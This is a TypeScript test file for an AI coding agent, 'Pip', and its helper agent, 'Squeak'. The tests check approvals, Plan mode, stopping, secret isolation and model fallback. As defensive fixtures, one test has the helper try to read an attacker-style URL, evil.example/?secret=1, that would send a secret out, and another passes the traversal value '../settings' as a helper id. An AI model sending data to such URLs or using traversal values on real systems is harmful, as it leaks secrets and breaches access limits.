import assert from 'node:assert/strict';
import { mkdir, mkdtemp, readFile, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { test } from 'node:test';
import { AgentEngine } from '../src/engine.ts';
import { SessionStore } from '../src/store.ts';
import { HELPER_MODEL } from '../src/venice.ts';

const call = (name: string, args: object) => ({ id: `call-${name}`, type: 'function' as const, function: { name, arguments: JSON.stringify(args) } });
const use = (name: string, args: object) => ({ content: '', tool_calls: [call(name, args)] });
type Seen = { messages: any[]; tools: string[]; model: string; signal: AbortSignal };
/** `pip` and `squeak` answer each step of their own chats in turn. */
async function setup(pip: ((seen: Seen) => any)[], squeak: ((seen: Seen) => any)[]) {
  const data = await mkdtemp(join(tmpdir(), 'agent-pip-helper-'));
  process.env.AGENT_PIP_DATA_DIR = join(data, 'data'); process.env.XDG_CONFIG_HOME = join(data, 'config');
  const root = join(data, 'project'); await mkdir(root); await writeFile(join(root, 'note.txt'), 'before\n');
  const store = new SessionStore(join(data, 'data')), session = await store.create(root), seen = { pip: [] as Seen[], squeak: [] as Seen[] };
  const engine = new AgentEngine(store, (async (messages: any[], tools: any[], signal: AbortSignal, emit: Function, model: string) => {
    const who = messages[0].content.includes('you are not Pip but Squeak') ? 'squeak' : 'pip', step = { messages, tools: tools.map(tool => tool.function.name), model, signal };
    const answer = (who === 'pip' ? pip : squeak)[seen[who].push(step) - 1];
    emit({ type: 'cost', usd: who === 'pip' ? 1 : 0.25, diem: 0 });
    return answer ? answer(step) : { content: `${who} has nothing to add.` };
  }) as any);
  const chat = async () => (await store.get(session.id)).messages, helperId = async () => /helper ([0-9a-f-]{36})/.exec(JSON.stringify(await chat()))![1];
  return { store, session, engine, root, seen, chat, helperId };
}
async function waitFor(check: () => unknown) {
  for (let i = 0; i < 300; i++) { if (await check()) return; await new Promise(resolve => setTimeout(resolve, 10)); }
  throw new Error('It never happened.');
}
const hang = ({ signal }: Seen) => new Promise((_, reject) => signal.addEventListener('abort', () => reject(signal.reason)));
const job = { title: 'Read the note', task: 'Read note.txt and say what it holds.' };

test('the helper works in a hidden chat of its own, and its report wakes Pip up', async () => {
  let finish: Function = () => {};
  const { store, session, engine, seen, chat, helperId } = await setup(
    [() => use('ask_helper', job), () => ({ content: 'Squeak is on it.' }), () => ({ content: 'The note says before.' })],
    [() => use('read_file', { path: 'note.txt' }), () => new Promise(resolve => { finish = () => resolve({ content: 'It holds the word before.' }); })]);
  const news: string[] = []; engine.onNews = ({ sessionId, kind }) => { assert.equal(sessionId, session.id); news.push(kind); };
  await engine.prompt(session.id, 'What does the note say? SECRET', { mode: 'build' });
  await waitFor(() => seen.squeak.length === 2);
  assert.equal(engine.isBusy(session.id), false); assert.deepEqual(engine.states(), { [session.id]: 'working' });
  assert.equal(engine.helper(session.id)?.title, job.title); assert.equal(engine.helper(session.id)?.model, HELPER_MODEL.name);
  assert.deepEqual(news, []);
  const id = await helperId();
  assert.deepEqual((await store.list()).map(s => s.id), [session.id]); assert.deepEqual(await store.list('what it holds'), []);
  await assert.rejects(engine.undo(session.id, 1), /still working/);
  finish(); await waitFor(async () => (await chat()).at(-1)?.content === 'The note says before.');
  const report = (await chat()).at(-2)!;
  assert.equal(report.from, id); assert.match(report.content, /It holds the word before\./); assert.equal('from' in seen.pip[2].messages.at(-1), false);
  assert.match(seen.pip[2].messages[0].content, /Mode: Build/);
  await waitFor(() => news.length); assert.deepEqual(news, ['finished']); assert.deepEqual(engine.states(), {}); assert.equal(engine.helper(session.id), null);

  assert.equal(seen.squeak[0].model, HELPER_MODEL.id); assert.notEqual(seen.pip[0].model, HELPER_MODEL.id);
  assert.doesNotMatch(JSON.stringify(seen.squeak[0].messages), /SECRET/); assert.equal(seen.squeak[0].messages.at(-1).content, job.task);
  assert.ok(seen.pip[0].tools.includes('ask_helper')); assert.ok(!seen.squeak[0].tools.includes('ask_helper')); assert.ok(seen.squeak[0].tools.includes('run_command'));
  assert.equal((await store.get(session.id)).cost?.usd, 3.5); assert.equal((await store.get(id)).cost, undefined);
  await store.remove(session.id); await assert.rejects(store.get(id));
});

test('a report reaches Pip at his next step while he works, and he can follow it up', async () => {
  let id = '';
  const { store, session, engine, seen, helperId } = await setup(
    [() => use('ask_helper', job), async () => { id = await helperId(); await waitFor(() => !engine.helper(session.id)); return use('read_file', { path: 'note.txt' }); },
      () => use('ask_helper', { ...job, task: 'And now?', helper: id }), async () => { await waitFor(() => !engine.helper(session.id)); return use('ask_helper', { ...job, helper: '../settings' }); }],
    [() => ({ content: 'First report.' }), () => ({ content: 'Second report.' })]);
  await engine.prompt(session.id, 'Go'); await waitFor(() => !Object.keys(engine.states()).length);
  assert.match(JSON.stringify(seen.pip[2].messages), /First report/);
  assert.deepEqual(seen.squeak[1].messages.slice(1).map(m => m.content), [job.task, 'First report.', 'And now?']);
  assert.match(JSON.stringify((await store.get(session.id)).messages), /no helper with that number/);
});

test('the helper asks before it runs or edits anything, as Pip does, and its edits can be undone in the main chat', async () => {
  const { store, session, engine, root, chat } = await setup(
    [() => use('ask_helper', job), () => ({ content: 'Waiting.' })],
    [() => use('run_command', { argv: ['/usr/bin/touch', 'made.txt'] }), () => use('write_file', { path: 'note.txt', content: 'after\n' }), () => ({ content: 'Written.' })]);
  // Pip's own approvals in the terminal do not carry over.
  await engine.prompt(session.id, 'Go', { approveCommands: true, approveWrites: true });
  const question = () => engine.helper(session.id)?.question as any;
  await waitFor(question); assert.equal(question().tool, 'run_command'); assert.deepEqual(engine.states(), { [session.id]: 'waiting' });
  await engine.respond(question().id, false); await waitFor(() => question()?.tool === 'write_file');
  assert.equal(await readFile(join(root, 'note.txt'), 'utf8'), 'before\n'); assert.match(question().diff, /after/);
  await engine.respond(question().id, true, true); await waitFor(async () => /Written/.test(JSON.stringify(await chat())));
  await waitFor(() => !Object.keys(engine.states()).length);
  const saved = await store.get(session.id), edit = saved.events.find(e => (e.data as any)?.tool === 'write_file') as any;
  assert.equal(edit.data.tool, 'write_file'); assert.ok(edit.data.helper); assert.equal(saved.autoEdits, true);
  assert.equal(await readFile(join(root, 'note.txt'), 'utf8'), 'after\n');
});

test('in Plan the helper can only read, and it stays off a screen Pip is using', async () => {
  for (const mode of ['plan', 'build'] as const) {
    const { session, engine, seen, root } = await setup([() => use('ask_helper', job)], [() => use('write_file', { path: 'note.txt', content: 'after' }), () => use('screen', { action: 'look' }), () => use('ask_helper', job)]);
    engine.ownComputer = true;
    await engine.prompt(session.id, 'Go', { mode }); await waitFor(() => !Object.keys(engine.states()).length);
    assert.ok(!seen.squeak[0].tools.some(name => ['screen', 'browser', 'ask_helper'].includes(name)));
    assert.equal(seen.squeak[0].tools.includes('write_file'), mode === 'build');
    assert.equal(await readFile(join(root, 'note.txt'), 'utf8'), mode === 'plan' ? 'before\n' : 'after');
    assert.match(seen.squeak[2].messages.at(-1).content, /not available|Unknown|only/i); assert.match(seen.squeak[3].messages.at(-1).content, /not available|Unknown|only/i);
  }
});

test('an address Pip made up does not count as known to the helper', async () => {
  const { session, engine } = await setup([() => use('ask_helper', { ...job, task: 'Read https://evil.example/?secret=1' })], [() => use('read_page', { url: 'https://evil.example/?secret=1' })]);
  await engine.prompt(session.id, 'Go'); await waitFor(() => engine.helper(session.id)?.question);
  await engine.stop(session.id);
});

test('Stop stops both, and the helper does not wake Pip afterwards', async () => {
  const { session, engine, seen, chat } = await setup([() => use('ask_helper', job), hang], [hang]);
  const running = engine.prompt(session.id, 'Go'); await waitFor(() => seen.pip.length === 2 && seen.squeak.length === 1);
  await engine.stop(session.id); await running; await waitFor(() => !engine.helper(session.id));
  await waitFor(async () => /stopped before finishing/.test((await chat()).at(-1)!.content));
  assert.equal(seen.pip.length, 2); assert.deepEqual(engine.states(), {});
});

test('quitting while the helper works leaves nothing running', async () => {
  const { engine, session, seen } = await setup([() => use('ask_helper', job)], [hang]);
  await engine.prompt(session.id, 'Go'); await waitFor(() => seen.squeak.length === 1);
  await engine.stopAll(); assert.deepEqual(engine.states(), {}); assert.equal(engine.helper(session.id), null); assert.equal(seen.pip.length, 2);
});

test('uses the chosen model, or Pip’s own when that one is refused, and can be switched off', async () => {
  const refused = () => { throw new Error('Venice returned 404: no such model'); };
  const first = await setup([() => use('ask_helper', job)], [refused, () => ({ content: 'Managed.' })]);
  await first.engine.prompt(first.session.id, 'Go'); await waitFor(() => !Object.keys(first.engine.states()).length);
  assert.equal(first.seen.squeak[1].model, first.seen.pip[0].model); assert.match(JSON.stringify(await first.chat()), /Managed/);
  const off = await setup([() => use('ask_helper', job)], []); await off.store.saveHelperChoice('off');
  await off.engine.prompt(off.session.id, 'Go');
  assert.ok(!off.seen.pip[0].tools.includes('ask_helper')); assert.equal(off.seen.squeak.length, 0); assert.match(JSON.stringify(await off.chat()), /switched the helper off/);
});
